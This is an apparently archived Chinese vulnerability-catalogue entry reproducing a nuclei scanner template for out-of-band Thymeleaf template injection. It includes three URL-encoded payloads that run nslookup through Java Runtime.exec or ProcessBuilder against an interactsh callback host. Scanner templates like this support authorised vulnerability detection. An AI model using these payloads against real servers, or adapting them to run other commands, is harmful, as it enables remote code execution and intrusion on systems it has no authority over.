---
title: 'thymeleaf-oob: Thymeleaf - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Thymeleaf
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/thymeleaf-oob.yaml
biupoc_url: https://poc.biu.life/ti/9A1KbytJDO_17lMChKhM2TkDFNeLVz2viZA8IiGJpxdm8IGvragNHVQhIPapBuiicMt3E4zz8fD6owbuhHHrzpld3tbm-99wCxM
references:
- https://snyk.io/blog/thymeleaf-injection/
- https://www.acunetix.com/blog/web-security-zone/exploiting-ssti-in-thymeleaf/
- https://modzero.com/en/blog/spring_boot_ssti/
- https://s4e.io/tools/thymeleaf-out-of-band-template-injection-ssti-scanner
- https://pentest-tools.com/vulnerabilities-exploits/thymeleaf-out-of-band-template-injection_26559
- https://beerpwn.github.io/ctf/2021/aero_CTF/web/Localization_is_hard/
- https://www.linkedin.com/posts/enzo-borel-27296ab6_from-ssti-to-ssti-to-rce-bypassing-thymeleaf-activity-7323770609950224384-av2W
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
---

# thymeleaf-oob: Thymeleaf - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9A1KbytJDO_17lMChKhM2TkDFNeLVz2viZA8IiGJpxdm8IGvragNHVQhIPapBuiicMt3E4zz8fD6owbuhHHrzpld3tbm-99wCxM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Thymeleaf
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Thymeleaf template injection occurs when user input is embedded in a template without proper sanitization. This can lead to remote code execution through Thymeleaf's expression language features.

## PoC

```yaml
id: thymeleaf-oob

info:
  name: Thymeleaf - Out of Band Template Injection
  author: ritikchaddha
  severity: high
  description: |
    Thymeleaf template injection occurs when user input is embedded in a template without proper sanitization. This can lead to remote code execution through Thymeleaf's expression language features.
  reference:
    - https://www.acunetix.com/blog/web-security-zone/exploiting-ssti-in-thymeleaf/
  metadata:
    max-request: 1
  tags: thymeleaf,oob,ssti,oast,dast,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "%24%7B%23rt%20%3D%20%40java.lang.Runtime%40getRuntime%28%29%2C%23rt.exec%28%27nslookup%20-type%3DSRV%20{{interactsh-url}}%27%29%7D"
        - "%24%7BT%28java.lang.Runtime%29.getRuntime%28%29.exec%28%27nslookup%20-type%3DSRV%20{{interactsh-url}}%27%29%7D"
        - "%24%7Bnew%20java.lang.ProcessBuilder%28%27nslookup%27%2C%27-type%3DSRV%27%2C%27{{interactsh-url}}%27%29.start%28%29%7D"

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4a0a00473045022100c635809efed83e261b096367e3a392a6410c0ac546ec584edaebf60ac260873b02201f999fe9db68dcda1ec0665b778076a732dd0a8e936bac37bbb0093d5da14289:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_thymeleaf-oob-thymeleaf-out-of-band-template-injection.yaml`](../../pocs/2025/2025_thymeleaf-oob-thymeleaf-out-of-band-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/thymeleaf-oob.yaml
- https://snyk.io/blog/thymeleaf-injection/
- https://www.acunetix.com/blog/web-security-zone/exploiting-ssti-in-thymeleaf/
- https://modzero.com/en/blog/spring_boot_ssti/
- https://s4e.io/tools/thymeleaf-out-of-band-template-injection-ssti-scanner
- https://pentest-tools.com/vulnerabilities-exploits/thymeleaf-out-of-band-template-injection_26559
- https://beerpwn.github.io/ctf/2021/aero_CTF/web/Localization_is_hard/
- https://www.linkedin.com/posts/enzo-borel-27296ab6_from-ssti-to-ssti-to-rce-bypassing-thymeleaf-activity-7323770609950224384-av2W
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
